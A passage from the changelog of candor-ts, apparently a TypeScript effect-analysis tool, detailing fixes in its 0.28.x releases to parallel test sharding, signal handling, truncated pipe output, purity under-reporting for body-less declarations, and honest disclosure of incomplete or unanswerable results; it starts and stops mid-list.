- **The test driver's children outlived the parent.** SIGTERM to `node test.mjs --parallel` left every
  shard alive with ppid 1, still scanning and still minting fixture trees nothing would sweep —
  measured at 4 orphans and 69 leaked directories. Ctrl-C hid it, because a tty signals the whole
  process group; a CI step timeout or a plain `kill` does not. Also measured on the way: **SIGTERM alone
  does not kill a shard.** Installing a JS signal listener replaces the default die-disposition, and the
  callback can only dispatch from the event loop — which a shard's 175 blocks of synchronous
  `spawnSync` scans never reach. So the sweep handler that exists to stop the fixture-tree leak is what
  makes the leaking process unkillable, and that is true of a plain `node test.mjs` too. TERM, a 500 ms
  grace, then KILL what is left; the children's `TMPDIR` is now one parent-owned directory, so the
  parent's sweep takes trees a SIGKILLed child could never sweep itself. 0 orphans, 0 trees.
- **`--parallel=N` and `CANDOR_TEST_SHARDS` are validated.** `3.7` reached the children as
  `--shard=0/3.7` and every shard exited 2, so the parent blamed the shards for a flag it wrote itself;
  `abc`, `-4` and `0` fell back to the core count with nothing on stderr — an operator setting the
  override precisely to stop an oversubscribed run got one, silently; `1e9` reached
  `Array.from({length: 1e9})`. Whole numbers 1..64, usage error and exit 2 otherwise, in `--shard`'s
  shape. An empty env var still reads as unset; an empty `--parallel=` does not.
- The driver's own relay now bounds its EAGAIN retry the same way and turns the run RED if a write was
  dropped — a dump it could not finish is an incomplete report, which is why `broke` exists.

## [0.28.2] — 2026-08-15

_A cardinal-sin fix. 0.28.1's body-less-declaration pass reopened, in two shapes, the hole it was
written to close — both found by a max-effort review of that patch, both live on npm and crates.io
until this release. The spec floor is unchanged at 0.28._

- **The `--parallel` driver could lose its own summary.** It relayed each shard's buffered stdout with
  `process.stdout.write` and then `process.exit()` — asynchronous on a PIPE, so the tail was discarded:
  measured at exactly 65536 bytes delivered with the `test: N passed` line GONE, and CI captures step
  stdout on a pipe. That is the identical defect `contract.mjs` was rewritten for one release earlier,
  in its sibling. Now `fs.writeSync`. Two more in the same driver: `spawn` has no `encoding` option (it
  is spawnSync/execFile's), so chunks arrived as Buffers and were decoded independently — 29 U+FFFD per
  264 KB, because the assertion names are dense with 3-byte characters; and a child's exit STATUS and
  SIGNAL were ignored, so a shard that printed valid counts and then died contributed them and let the
  parent exit 0.

- **`ci/shard-check.sh`'s red branches were dead code.** It read the summary with `tail -1`, but
  `scratch.mjs`'s exit sweep prints its kept-trees line AFTER the summary on any FAILING run — so a
  genuine failure came back as "could not parse the baseline summary", the could-not-evaluate collapse
  this same release fixed in the self-gates. Anchored on `^test: N passed` instead, and falsified.
  Its header also claimed an index-union check that does not exist; the comment now states what the
  sum CANNOT catch, including that it passed a "parallel" driver which was sequential by construction.

- **`--agents` truncation is stated rather than swallowed.** Catching EPIPE stopped `| head` being a
  failure, but restored a truncated contract with exit 0 and an empty stderr — verbatim the defect that
  rewrite removed. It now writes one stderr line naming the byte count, and still exits 0.

- **The self-gate's exit-2 branch is gated on the Exec verdict.** It fired before half (2) was reported,
  so an ESTABLISHED AS-EFF-006 violation was announced as "not a violation, the boundary was never
  judged" and the FAILED line was unreachable — the collapse it fixed, inverted.

- **⚠ `declare function f(); declare namespace f {}` read PURE — the axios cardinal sin, reopened.**
  The UMD/ambient typings shape of jQuery, lodash, moment and chalk. `overloadImplOf` tested `!!d.body`,
  and a `ts.ModuleDeclaration` HAS a body (its ModuleBlock), so the namespace was taken for the overload
  implementation, the `Unknown` was dropped, and the caller was certified pure: `wrote 0 effectful
  functions`, `deny Unknown` exit **0**. Fixed with a node-kind guard — only a form that can carry a
  FUNCTION body can be an implementation.

- **⚠ A caller through a RE-DECLARING intermediate abstract class VANISHED from the report.** Absence
  from `functions` is a positive purity claim (SPEC §2 rule 3), and both `deny Unknown` and `deny Fs`
  passed over a real `Fs`. Making `answeredByLocalBody` climb transitively removed the base member's
  `Unknown`, but the dispatch-site fan-out is still ONE level — the `Unknown` had been COMPENSATING for
  that, and the climb deleted the compensation without supplying what it compensated for. Reverted to
  direct-only: over-charging that shape is survivable, under-reporting it is not. Transitive fan-out
  (building `classOverrides` transitively, as `classDescendants` already is) is the real fix, filed.

- **The overload skip now depends on an EDGE BEING FORMED, not on finding a declaration.** `nodeName` is
  minted only for `projectFiles` while the symbol spans the whole program, so an unresolved target
  dropped the charge AND formed no edge — a disclosure pass failing OPEN.

- **And the control that let the second one ship was VACUOUS.** The "three-level hierarchy" row asserted
  `Fs` on a hierarchy whose middle class re-declared nothing, so `classOverrides` already linked the
  concrete override straight to the base: it passed identically on an engine WITHOUT the change it
  claimed to guard. Replaced with a re-declaring hierarchy and a base-typed receiver, asserting the
  caller is not LOST — and both new rows were verified to FAIL on the shipped 0.28.1 engine.

## [0.28.1] — 2026-08-15

_Post-release review fixes. 0.28.0 shipped, then a high-effort review of that work found
defects in it — three of them a defect of the same class as the fix that introduced them. The
spec floor is UNCHANGED at 0.28: no contract moved, so this is a build-version patch._

- **`npm test` runs the behavioural suite in parallel: 346s → 139s locally** (`test.mjs` itself
  286s → 74s, 3.9× on 12 cores). `--shard=I/N` filters top-level blocks; `--parallel[=N]` runs those
  shards as children and sums them. The blocks were already independent — `{}`-scoped, each minting its
  own temp tree — so this changes how the suite runs, never what it asserts.

  Sharding lives in the script rather than a CI matrix on purpose: `ci.yml` runs `npm test` precisely
  so that a gate added locally cannot be silently missing from CI (the probe and mcp/watch suites once
  were), and this way the speedup reaches developers too.

  **`ci/shard-check.sh` is the correctness gate, and it earned itself twice.** It asserts the shards'
  pass totals SUM to the unsharded total, because a shard filter fails by silence: a block claimed by no
  shard does not error, it just never runs, and CI shows N green shards. (a) The first block-finder used
  a regex for a bare `{` at column 0 with backtick-parity tracking to skip fixture source. The parity
  desynced — backticks appear in comments and plain strings — and it found 96 real blocks and 79 in
  template literals where the truth is **175 real and none**. 79 blocks then ran in EVERY shard: 2,782
  assertions against 1,348. Now the block list is parsed with `ts.createSourceFile`. (b) A planted
  lost-block probe drops the total to 1,332 and reddens the gate.

  **And the thing shard-check could NOT see:** the first driver used `spawnSync` in a `map`, which
  blocks until each child exits — parallel by name, sequential by construction, measured at 289s against
  286s. The totals are identical either way, so only the clock catches it. Now `spawn` + `Promise.all`.
- **⚠ The F1 fix OVER-CHARGED function-scoped overloads — the exact failure it claimed to guard.** The
  last-write-wins delete mirrors `fns.set` only at MODULE level: a function-scoped unit carries a
  `#line:col` suffix, so each signature held a distinct key, the implementation's delete never reached
  them, and every signature was charged `Unknown[native:]` over code in the same file. `deny Unknown`
  flipped 0 → 1. The guard is now the SYMBOL, which every overload shares at any scope.

- **…and fixing that revealed a silent under-report older than this work.** The checker resolves a call
  to the SIGNATURE; function-scoped, that is a distinct empty unit, so a function calling a nested
  overloaded function that writes a file read PURE. The signature now EDGES to the implementation.

- **`answeredByLocalBody` saw only DIRECT overrides**, so one intermediate abstract class defeated the
  CHA exclusion — `Base → Mid → Impl` charged the base though the sole concrete implementation was
  analyzed. Now climbs transitively. Corpus deltas re-measured and unchanged.

- **`scratch.mjs` made the test harness UNKILLABLE.** Installing a signal listener replaces Node's
  default disposition, so `process.kill(process.pid, sig)` re-entered the handler forever — Ctrl-C swept,
  re-signalled, swept. `removeAllListeners` first. An uncaught throw also swept away the trees whose
  paths the crash had just printed.

- **`--agents` piped to an early-closing reader CRASHED.** The truncation fix introduced EPIPE: exit 1
  and a raw Node stack trace where the old path exited 0 silently. Swallowed, and EAGAIN (>64 KiB on a
  non-blocking pipe) now retries rather than throwing.

- **exit 2 is "could not evaluate", not a violation** — the self-gate reported the ⟨0.21⟩ fail-closed
  verdict as a red boundary. Found by review in the java arm; all three self-gates shared the collapse.

## [0.28.0] — 2026-08-14

- **A `scan.mjs` comment illustrating a refusal document** named the previous floor.

- **Self-gate (SPEC §7.12), and the first attempt would have proved nothing.** candor-ts was the one engine
  not gated by its own product. The first run analysed ONE file — `Cases.ts`, the test fixture — because
  the engine's own implementation is `.mjs` and that needs `--allow-js`: 38 functions, none of them the
  engine, and a verdict that reads like an answer. With the flag, 488 across 18 files. Two halves: the
  whole engine under `deny Net Db Ipc`, plus an assertion that the Exec units are exactly the three
  self-invocation sites. Falsified in all three directions.
- **The test harness sweeps its own fixture trees.** `project()` minted a temp tree per fixture and removed
  none — 45,280 `candor-ts-test-*` directories in `$TMPDIR`, ~1,300 per run, and a listing of `$TMPDIR` is
  what once made a `privacy-manifest --verify` take 72 seconds. `scratch.mjs` registers and sweeps on exit,
  including on SIGINT/SIGTERM, but KEEPS the trees when a run FAILED — a failing assertion prints a path
  into one of them. A passing run now leaks 0.
- **AGENTS.md points at the umbrella**, and the two verdict-spec assertions now derive the floor from
  `scan.mjs --version` rather than a literal.

- **⚠ CARDINAL SIN — a caller of a BODY-LESS LOCAL DECLARATION read PURE, and `deny Unknown` was green
  on it.** `localName` mints a unit for any declaration it can name and never asks whether that
  declaration has a BODY. An ambient `declare function`, any member of a local `.d.ts`, an `abstract`
  member no subclass overrides — each got a unit, the call site edged the caller to it, and the unit was
  EMPTY, so the caller unioned nothing and was certified pure. That is a purity claim over code the
  engine never saw. `deny Unknown` — the gate whose entire purpose is *fail if candor cannot see what
  this reaches* — exited **0** where candor-rust, candor-java and candor-swift all exit 1 on the same
  input. Now the declaration carries `Unknown` and the existing least-fixpoint carries it caller-ward.
  Pinned four-way by **conformance PART 46**, which reddens on ts alone with this fix reverted.

  FOUND ON REAL CODE by `candor/bin/corpus.sh`, and not reachable from any fixture anyone had thought to
  write: candor-ts's **entire report for `axios` is 54 `index.d.ts` declarations** while its 61 `.js`
  implementation files are never analyzed — `analyzed.count: 54` with `functions: []` and no
  `unanalyzed`, which is ⟨0.24⟩ **row 2**, the row that tells a consumer to believe the report and not
  hedge. THE SIBLING ROUTE: this same shape in a *dependency* has been pinned since the scan-boundary
  work (conformance PART 21, and this repo's own `boundary:` suite). Nobody asked it of the project's
  own source.

  REASON CLASSES follow §4's dividing line and the family's existing spellings — `native:<name>` for an
  ambient/`.d.ts` declaration (a boundary to code we cannot analyse, §4's definition verbatim; java
  spells the same shape `native:<method>`, rust `native:extern fn`), `dispatch:<owner>.<member>` for an
  `abstract` member, which is an unresolved dispatch with both halves nameable and swift's spelling for
  it. §4 makes the class per-language and best-effort, so this is the licensed use, not a new rung — no
  spec version moves.

  **THE OVER-CHARGE HALF, measured, because closing an under-report is exactly where fabrications get
  introduced.** A body-less declaration is charged only when NO LOCAL BODY ANSWERS IT: a base member with
  a local bodied override is already resolved by the class-CHA at the dispatch site, and charging the
  empty base too would manufacture uncertainty over code the engine can see. On the corpus that
  distinction is the whole difference — with it, **zod +0** (its one abstract, `ZodType._parse`, is
  overridden locally) and **hono +18 → +9**; without it, hono's `EventProcessor` (six abstracts, three
  local subclasses) and zod's would both have been charged. The nine that remain on hono are all true
  positives: `Deno.mkdir`/`writeFile` are Fs and `Deno.upgradeWebSocket`/`FetcherLike.fetch` are Net,
  all declared in local `.d.ts` shims with no body. Separately, the OVERLOAD SET is why the marker
  mirrors `fns.set`'s last-write-wins exactly — N body-less signatures precede the implementation under
  the same unit name, so a naive marker would call every overloaded function in every project
  unanalysable. Both controls are fixtures in `test.mjs`.

  RESIDUAL, stated because the axios headline invites over-reading it: this closes the *"candor cannot
  see"* channel, not the blindness itself. `deny Unknown` on axios now exits 1, but **`deny Net` still
  exits 0** — recovering that would mean analyzing the `.js` implementation, a different question.

- **`--agents` truncated the contract when stdout was a PIPE.** `printAgents` used `console.log` /
  `process.stdout.write` and scan.mjs called `process.exit(0)` on the next line, discarding Node's
  asynchronous stdout buffer: **8170 of 23121 characters**, cut mid-sentence, exit 0, nothing on stderr.
  An agent piping `candor-ts --agents` into its context silently read a third of its own instructions.
  Now a synchronous `fs.writeSync(1, …)` loop. The header on that function claimed one shared
  implementation "can never diverge within an install" and it was still wrong — query.mjs `break`s and
  drains on the way out, scan.mjs exits — so sharing the PRINTER did not share the EXIT. **The sibling
  route again**, in the caller the shared function existed to protect. Fixed in the printer, so the next
  caller inherits it. Only a pipe was affected, which is why a shell redirect to a file looked fine and
  only the suite's `execFileSync` ever saw it.

- **⟨0.28⟩ the MCP gate's ANDed boolean went silent on the PARTIAL case — `judgedNothing` is the ARRAY
  here too, and `noManifest` rides with it.** `candor_gate` emitted `judgedNothing: true|undefined` where
  SPEC §2 pins an array. The comment defending the boolean rested on one premise — *"this tool's document
  is ONE gate verdict about ONE locator"* — which the same file contradicts: `report` is a PREFIX
  (`DEFAULT_PREFIX`; `loadReportLoud`'s own message reads *"every report found at prefix … failed to
  load"*). One VERDICT is not one REPORT, which is precisely §2's reason for the array: *"a verb reading
  a prefix answers over many sibling reports, and WHICH of them judged nothing is the whole of the
  actionable content"*. It did not merely lose *which*: `loadGateReport` computes the flag as an AND over
  siblings, so the PARTIAL case — the common one — emitted `false` and therefore **no caveat at all**.
  MEASURED 2026-08-13 on a two-report prefix, one judged-nothing and one carrying a real function: the
  tool returned `{"ok":true,"violations":[]}`, silent, over a surface half of which was never judged — on
  the one channel whose consumer cannot ask a follow-up question. `noManifest` (SPEC §2 row 3) now rides
  with it for the reason that row exists; the `unverified` route in this same file already emitted both,
  and the gate route is its sibling that was never brought along. `ok` still consults neither key
  (⟨0.24⟩'s gate carve-out). The existing test asserted `judgedNothing === true` and now asserts the array
  NAMES the report — strictly stronger, since `=== true` passed for an engine that knew something was
  unjudged but not which.

- **⟨0.28⟩ the verdict document carries `ignored` — the policy lines the parse dropped** (SPEC §6.2,
  *"AND THE CONDITION IS A DROPPED LINE, NOT AN EMPTY POLICY"*). The zero-rule refusal fires only at ZERO
  survivors, so the discontinuity ran the wrong way: 0 of 10 rules parsing refused at exit 2, while 1 of
  10 wrote `{"ok": true, "violations": []}` at exit 0 and said nothing about the nine gates never asked —
  a 90%-gateless green, at every fraction below 100%. Measured here 2026-08-12: all four lines warned on
  stderr, both verdict documents silent. Refusal is the wrong remedy (it would break the
  forward-compatibility leniency §6.2 defends), so disclosure is: `ignored: [{line, text, reason}]` on
  the verdict, `line` 1-based over the normalized split, `text` the source line **verbatim** (before
  comment-stripping and trimming, unlike `unevaluated`'s `rule`), `reason` the same sentence stderr
  carries. **Both gate routes**, in the same position, pinned by a whole-document byte-equality row.
  Distinct from `unevaluated`, and the distinction is load-bearing: that key carries rules that PARSED
  and could not be answered, this carries text that never became a rule at all. Omitted when nothing was
  dropped, so a clean policy's verdict stays byte-identical; `ok` and every exit code ignore it. A FATAL
  policy error (a typo'd effect token) still refuses at exit 2 with `unevaluated` and no `ignored` — a
  refused run has no verdict for a dropped line to have shrunk. Built inside `parsePolicy`'s error
  recorder rather than as a second pass, and kept off `errors` itself so `parsepolicy`'s pinned witness
  shape is untouched. **Four routes**: both CLI gates, the MCP `candor_gate` tool — measured returning
  `{"ok":true,"violations":[]}` to an agent over a policy 3 of whose 4 lines were dropped, with the
  warnings on the *server's* stderr, a channel the agent never reads — and the LSP's live gate, where
  there is no document so the log channel carries the dropped lines with their line numbers (squiggles
  are that surface's entire vocabulary, so their absence reads as the whole gate).

- **⟨0.28⟩ a repeated `--out` is refused, with the fail-closed report at EVERY prefix named** (SPEC
  §3.3.1, *"AND A REPEATED `--out` IS THE SAME RULE — filed as an open question by the rung that wrote
  the sentence above, which is the tell"*). ⚠ Measured here 2026-08-12: `--out A --out B` took the LAST
  at exit 0, leaving `A.json` **byte-identical to the previous good run** — a stale green whose reader
  has no way to learn it lost, and a `gate --report A` over it answers from a scan that never ran. Now
  every distinct prefix named is ARMED (its previous §2 reports rewritten to the ⟨0.21⟩ Row-1 no-claim
  shape, §2.2 sidecars taken with them, the input exemption still asked per file) and the run exits 2;
  the exit precedes the scan, so the hand-back never runs and the placeholders STAND. A `--gate-json`
  file sink in the same argv holds its armed refusal, and the `--json` / `--gate-json -` streams carry
  their documents naming this cause. Two spellings of one prefix are ONE sink (`--out A --out ./A` from
  A's own directory) and are not refused; a single `--out` is unchanged. `allOutPrefixes` is one walk
  with `preScan`'s value rules, `preScan` keeping its `.last` — two walks is how the repeated form and
  the single form come to disagree about which tokens are prefixes at all.

- **⟨0.28⟩ an advisory verb over a configured ZERO-RULE policy answers with the caveat document**
  (SPEC §2, *"AND AN ADVISORY VERB OVER A ZERO-RULE POLICY ANSWERS THE SAME WAY"* + *"THE LIST OF
  ADVISORY VERBS IS ILLUSTRATIVE, NOT CLOSED — `fix` takes this too"*). §6.2 makes a configured policy
  that yields no rules an exit-2 refusal for the GATE; these four verbs share that loader and the rung
  did not touch them. Measured here 2026-08-12 over `# no rules yet`: `whatif` → `{…,"ok":true}`, `fix`
  → `{"crossing":false,"reason":"not-forbidden"}`, `fix-gate` → `{"ok":true,"remedies":[]}`,
  `unverified` → `{"ok":true,"unverified":[]}`, all exit 0 including `--strict`. *not-forbidden* by a
  policy that forbids nothing is vacuously true. They now emit the caveat document — `unevaluated`
  carrying one whole-policy entry, in the exact spelling this engine's own gate routes already use
  (`policyZeroRules`, one builder) — with the **result keys withheld** and the **exit unchanged**. `fix`
  emits **no `crossing` key**: present exactly when the verb answered. **All three surfaces**: the CLI,
  the MCP `candor_whatif`/`candor_fix`/`candor_unverified` tools, and the LSP, where the editor has no
  exit code and no JSON document so both channels collapse onto the log/message one — `✓ no policy rule
  fires` and `Net isn't forbidden here; no boundary fix needed` are the prose spelling of `ok: true`, and
  the live gate's silent squiggle-free editor is §6.2's harm where it is least visible. A policy that is
  NOT configured is untouched — that remains the honest way to say "I am not gating".

- **⟨0.28⟩ the third row is not the first row: `noManifest`** (SPEC §2, *"AND THE THIRD ROW IS NOT THE
  FIRST ROW — measured, two engines report it as one"*). Over `{"candor":{…},"functions":[]}` with no
  `analyzed` key at all, this engine listed the file under `judgedNothing` and its note said the report
  *"say[s] they JUDGED NOTHING (`analyzed.count: 0`)"* — measured here 2026-08-12. The report declares
  nothing. The hedge is the right direction (row 3's own instruction is *no manifest, no claim*) but the
  disclosure was false, and it holed ⟨0.28⟩'s own pin, which defines `judgedNothing` as *reports
  declaring `analyzed.count: 0`*. Row 3 now has its own pinned key `noManifest: ["<report path>", …]`,
  raising `incomplete` like the others and omitted when empty, on the answer documents, the Rung A caveat
  document, the advisory documents (`ok` withdrawn), the `baselineNoManifest` half of `gains`, and the
  MCP `candor_unverified` tool; the human notes get their own sentence, pointing at the repair that
  actually applies (a producer that emits a manifest, not a scan that reaches a conclusion). Row 1 keeps
  `judgedNothing` and **row 2 (`count: n>0`, `functions: []`) still does not hedge at all** — the control
  that makes the other two mean anything. The gate's own note already named all three conditions
  honestly and is unchanged.

- **⟨0.28⟩ the locator forms are pinned** (SPEC §3.1, *"AND HERE IS WHAT EACH LOCATOR FORM RESOLVES
  TO"*). No behaviour change — this engine was measured correct on all three — but three engines were
  found disagreeing invisibly, so the contract is now a row rather than an observation: a **FILE** locator
  resolves to that file and its §2.2 sidecars and never unions the prefix siblings beside it; a
  **PREFIX** resolves to the whole matching set, unioned, for the descriptive verbs as well as the gate;
  a **DIRECTORY** resolves to the reports discovered inside it. Each arm is pinned on both the
  descriptive and the gate route, and each was falsified against a mutant carrying the defect the other
  engines shipped.

- **⟨0.28⟩ Rung A: `show` and `map` emit the CAVEAT DOCUMENT instead of their result when hedging**
  (SPEC §2, *"A verb whose pinned shape cannot carry the caveat MUST emit the CAVEAT DOCUMENT INSTEAD
  of its result document"*). Not a result document with the caveat omitted, and not an empty result of
  the pinned shape. Measured here 2026-08-12 over a report declaring one `unanalyzed` unit: `show
  --json` answered its bare ARRAY with no caveat on any channel — the only descriptive verb of the
  seven with no completeness reader at all — and `map --json` MERGED the caveat keys into its module
  namespace, disclosing the collision loudly while still dropping the displaced row. Both now answer
  `{"incomplete": true, "unanalyzed"/"judgedNothing": …}` and nothing else on the hedge path. The
  `@`-prefix escape §2.2 uses for sidecars is unavailable and the ruling names this engine for why: an
  npm scoped package is `@scope/name`, so `@incomplete` is a key a real module could own. The type
  change is deliberate — a consumer doing `for (const x of doc)` gets a TypeError rather than a silent
  zero-iteration loop. `show` also gains the prose ⚠ INCOMPLETE note it never had, and its empty
  sentence stops citing the ⟨0.21⟩ purity convention over a report that cannot back it. **Both routes**:
  the CLI and the MCP `candor_show`/`candor_map` tools, the surface where an agent has no follow-up
  question available to it. Exits unchanged (0); the `map` collision warning is deleted because the
  condition it disclosed is no longer constructible. Healthy output byte-identical on both channels and
  both surfaces, diffed against the pre-change files.

- **⟨0.28⟩ the scan target expands to the files the run will PARSE** (SPEC §3.3.1, *"AND THE SCAN
  TARGET EXPANDS TO THE FILES THE RUN WILL PARSE"* — the residual the exact-artifact ruling
  deliberately left, and the clause names this engine's reproduction). ⚠ Measured live here
  2026-08-12: `candor-ts tsconfig.json --gate-json src/main.ts` armed the refusal verdict OVER the
  operator's source file, then reported the parse failure it had itself caused, and **exited 0** —
  unrecoverable loss of the operator's own code, published as success. Arming happens at parse time,
  before the file walk, so the set of files the run will read is not yet knowable; the check is the
  narrow one stated over what IS: **a sink that lies under the target and bears an extension this
  engine parses (`.ts/.tsx/.mts/.cts` and the `.js` family, which a tsconfig `allowJs` puts in the
  parse set) is refused at exit 2, having written nothing.** Never containment —
  `<target>/.candor/verdict.json` is under the target and is not source, so the recommended layout
  keeps gating for real, which is the control that separates this from the fix the ruling rejects
  (a containment rule was tried here once and "took 33 tests with it"). "Under the target" is under
  the target's ROOT DIR, computed by the same three-way test the run roots itself with — a tsconfig
  FILE target roots at its directory, which is exactly the measured spelling. Asked on the
  duplicate-`--gate-json` route as well, so a second sink cannot smuggle the refusal document over
  source the single-sink route refuses to touch.

- **⟨0.28⟩ a corrupt sibling report is disclosed as UNREADABLE, not `judgedNothing`** (SPEC §2's
  corruption-per-key-role ruling; the ⟨0.28⟩ caveat key set). Measured via candor-spec's key-shape
  harvest over an intact report with an unparseable `.dep` sibling under the same locator: rust and
  swift answered `incomplete: true` alone, while this engine listed the corrupt file under
  `judgedNothing` — a fabricated `analyzed.count: 0` claim about bytes nobody could read — and
  `reportUnanalyzed` skipped the same file with a bare `catch`. `reportCompleteness` now carries a
  third arm, `unreadable`, which raises `incomplete: true` with NO wire key of its own (the family
  shape) and names the file on the human channel with the true gate line (`gate --report` exits 2
  over a corrupt member, unlike count-0); `unverified`/`fix-gate`/`whatif` withdraw `ok` over it and
  keep their findings. The gate/MCP ANDed `reportJudgedNothing` keeps its fail-closed reading; the
  corrupt-ONLY locator still refuses loudly (exit 2). Exit codes unchanged — byte-verified old-vs-new
  over intact, armed and judged-nothing states across seven verbs and three `gains` pairings: zero
  diffs.

- **⟨0.28⟩ `gate --report`: the input guard covers what the locator EXPANDS to** (SPEC §3.3.1 (3),
  *"AND AN INPUT LOCATOR NAMES A SET — COMPARE THE EXPANSION, NEVER THE TOKEN"*). The guard compared
  `--gate-json` against the raw `--report` token while `loadGateReport` reads the token's expansion, so
  `gate --report r --policy P --gate-json r.json` destroyed the operator's report at exit 2 — measured,
  with the diagnostic blaming the report ("has no functions array") for the corruption the run
  inflicted — and the no-`--report` discovery spelling destroyed the discovered `.candor/report.json`
  identically. The §2.2 sidecars are covered too: `--gate-json <the callgraph>` wrote a REAL verdict
  over the pair's other half at exit 1, a success. `gateReportInputFiles` (query-core.mjs) enumerates
  the exact files by the loader's own `reportFilesAt` rule, kept adjacent so guard and loader cannot
  drift; `<stem>.gate.json` stays a permitted sink (the beside-the-report verdict layout), pinned by
  the control test.

- **⟨0.28⟩ the DESCRIPTIVE verbs carry the ⟨0.21⟩ completeness manifest too** (SPEC §2). The
  re-disclosure MUST was written over the instance it was found in — "a report-consuming verb whose
  VERDICT could change" — and ⟨0.28⟩ corrects it to the condition that makes it true: the obligation
  binds **any verb whose output could be read as a negative finding about the code — a verdict, an empty
  result set, or a zero count**. candor-ts implemented the narrow reading, so its six report-only verbs
  were never taught about it. MEASURED over the standard post-failure artifact (`analyzed.count: 0` plus
  a non-empty `unanalyzed` — what an armed run leaves on disk): `where Fs` →
  `{"directly":[],"inherited":[]}`, `map` → `{}`, `blindspots` → `{"sources":[],"totalUnknown":0}`,
  `reachable` → `{"entryPoints":0,"effects":{}}`, `containment` → `{"contained":[],"ambient":{}}`,
  `tour` → `{"reaches":[]}` — six flat all-clears at exit 0 with no hedge on either channel, one of them
  reporting *no blind spots* out of a report whose own manifest names a file candor could not read. A
  consumer cannot tell *nobody performs Fs* from *nothing was examined*. All six now add
  `"incomplete": true` (plus `unanalyzed` and/or `"judgedNothing": true`) to the same document and
  withdraw the reassuring sentence from the human arm, with the INCOMPLETE note above the answer — it
  qualifies a NON-empty result as much as an empty one. **Verdict-preserving: every exit code is
  unchanged in all 414 measured (state × verb × mode) cells.** The same caveat rides the five MCP tools
  (`candor_where`, `candor_map`, `candor_blindspots`, `candor_reachable`, `candor_containment`) — the
  agent is the consumer that cannot ask a follow-up question — and `containment <baseline>` folds in the
  BASELINE's manifest as well, since its answer is a difference and a partial baseline manufactures a
  leak at exit 1 exactly as a partial current tree hides one at exit 0.
  **The second cause was needed and absent:** `analyzed.count: 0` is read through the same
  `reportJudgedNothing` predicate `gate --report`, the MCP gate and the LSP already use, because a report
  that judged nothing carries no `unanalyzed` (there is no unread FILE to name) and a manifest-only
  reader sees it as complete. It reaches both DISCLOSURE channels and stops at the exit code — ⟨0.24⟩
  ruled that one explicitly ("a disclosure, not an exit code"), and the note says the opposite thing for
  each cause rather than sending the reader to a CI job that will pass. The advisory verbs (`unverified`,
  `fix-gate`, `whatif`) take the count-0 cause on their document and prose too — `unverified` was
  answering `{ok: true, unverified: []}` over a report that judged nothing — while both `--strict` exits
  stay keyed on the manifest alone. **Controls:** an INTACT report is byte-identical on both channels
  (no key, no note, no re-ordering); a report with `analyzed.count > 0` and `functions: []` is NOT
  hedged, because that is the all-pure claim §2 rule 3 requires a consumer to believe; and `map`'s
  top-level user namespace discloses a colliding module row by name rather than dropping it silently.
  `show` is deliberately NOT included: its document is a top-level JSON array with nowhere to hang a key,
  and fixing only its human channel would move the false all-clear rather than remove it — it needs a
  shape ruling, four-way.

- **⚠ ⟨0.28⟩ `impact` and `path` gate a BAD TARGET** (corpus-audit #3, conformance §17 (1b)). A
  nonexistent function answered `{"fn":"zzz","affectedCount":0,"affected":[],"entryPoints":[]}` and
  `{"effect":"Net","fn":"zzz","path":[]}` at **exit 0** — an authoritative all-clear about a question
  never posed. On the blast-radius verb `affectedCount: 0` is the strongest claim in the vocabulary
  ("nothing calls this, safe to change"), and a typo in a CI script or an agent's generated query read
  back as reassurance. Measured four-way on a valid report: rust exit 2 / exit 2, java exit 2 / exit 2,
  swift (no `impact` verb) / exit 2 — a one-engine divergence, and §17 (1b)'s comment already assumed it
  closed ("path/impact already gate"). Both verbs now exit 2 with `no function matching '<target>'`, on
  BOTH arms: `path`'s human arm always gated while `--json` — the arm a CI script and an agent read — did
  not, so the gate is hoisted above the JSON/human split rather than left on one route. The target
  resolves against the callgraph keys UNIONed with the report's fn names, the same set mcp.mjs's
  fn-existence guard uses, so the CLI and the MCP surface refuse the same names.
  **Three answers, not two**, and the separation is the point: *there is no call graph* keeps its
  ⟨0.28⟩ `unanswerable` document; *the graph says no* is still a determined negative at exit 0 (a fn that
  genuinely affects nothing still answers `affectedCount: 0`, one that genuinely does not reach an effect
  still answers `path: []` — withdrawing those to catch the fabricated one is the ⟨0.24⟩ count-0 mirror
  defect); *there is no such function* is the new stderr usage error, carrying no `unanswerable` key.
  Unchanged, and NOT part of this rung: a typo'd EFFECT on `path` (`path <real fn> Netwerk`) still exits
  0 with `path: []` — measured, that is what rust, java and swift all do, so gating it here would be a
  fresh one-engine divergence. Worth a four-way rung of its own, since `where` refuses the same typo.
- **⚠ ⟨0.28⟩ the §2.2 sidecars go with the armed report — deleted, not emptied** (SPEC §3.3.1). An armed
  report beside a LIVE `.callgraph`/`.hierarchy`/`.locs` is a pair that contradicts itself, and §2.2 gives
  the sidecar no provenance to arbitrate with. Not decorative: `callers`/`whatif`/`fix` are answered FROM
  the callgraph, because a currently-pure function is absent from the report by §2 rule 3. Measured on
  this engine — baseline `f` pure with caller `g`; the new version gives `f` an `fs.readFileSync` and adds
  caller `h`; the run exits 2 on an unknown flag — `callers f` answered exit 0 with `direct: [src.app.g]`,
  confident and wrong, and an agent reads that as safe-to-edit. `<stem>.gate.json` and `encountered-*` are
  NOT taken: a gate verdict is the verdict sink's own document. The sidecars follow only if the report
  write SUCCEEDED, and an orphan handed back by the ⟨0.28⟩ disarm brings its sidecars back with it.
  Conformance PART 37 (d) SKIP → PASS.
- **⚠ ⟨0.28⟩ `callers` discloses UNANSWERABLE in the machine channel** (SPEC §3.3.1). Deleting the
  sidecar with the armed report (above) removes the confidently WRONG answer; it does not by itself
  produce an honest one. `callers <f> --json` over an armed pair answered
  `{"of":[],"direct":[],"transitive":[]}` at exit 0 while the human arm said "no function in the call
  graph matches that name" — both determined negatives. A consumer reading `direct`, or defaulting it
  (the fail-open idiom ⟨0.24⟩ names on every key in this format), was told NOBODY CALLS this function:
  "safe to edit" over a pair whose honest answer is "this run judged nothing". Now
  `{"of": […], "unanswerable": "<why>"}` AND exit 2, in both channels and on the `--include-unknown`
  frontier arm too — §3.3.1 permits either, but the key alone still lets `d.direct ?? []` read as a
  determined negative and the exit alone leaves a JSON consumer holding an empty document (matching
  candor-rust `358e117` / candor-java `927252c`). **Only "no graph at all" is unanswerable**: a function
  with genuinely no callers over a complete graph still answers `direct: []` at exit 0, and a name absent
  from a real graph is still `no function matching` at exit 2 — three control rows pin that, so the fix
  cannot decay into `callers` refusing everything. The MCP `candor_callers` already failed closed here
  (`isError: true` from its fn-existence guard), measured rather than assumed.
  Conformance PART 37 (e) SKIP → PASS.
- **⚠ ⟨0.28⟩ `impact` and `path` discloses UNANSWERABLE too** (SPEC §3.3.1). The rung `callers` (above)
  measured on its two siblings and left open. Over the same armed pair, `impact <f>` answered
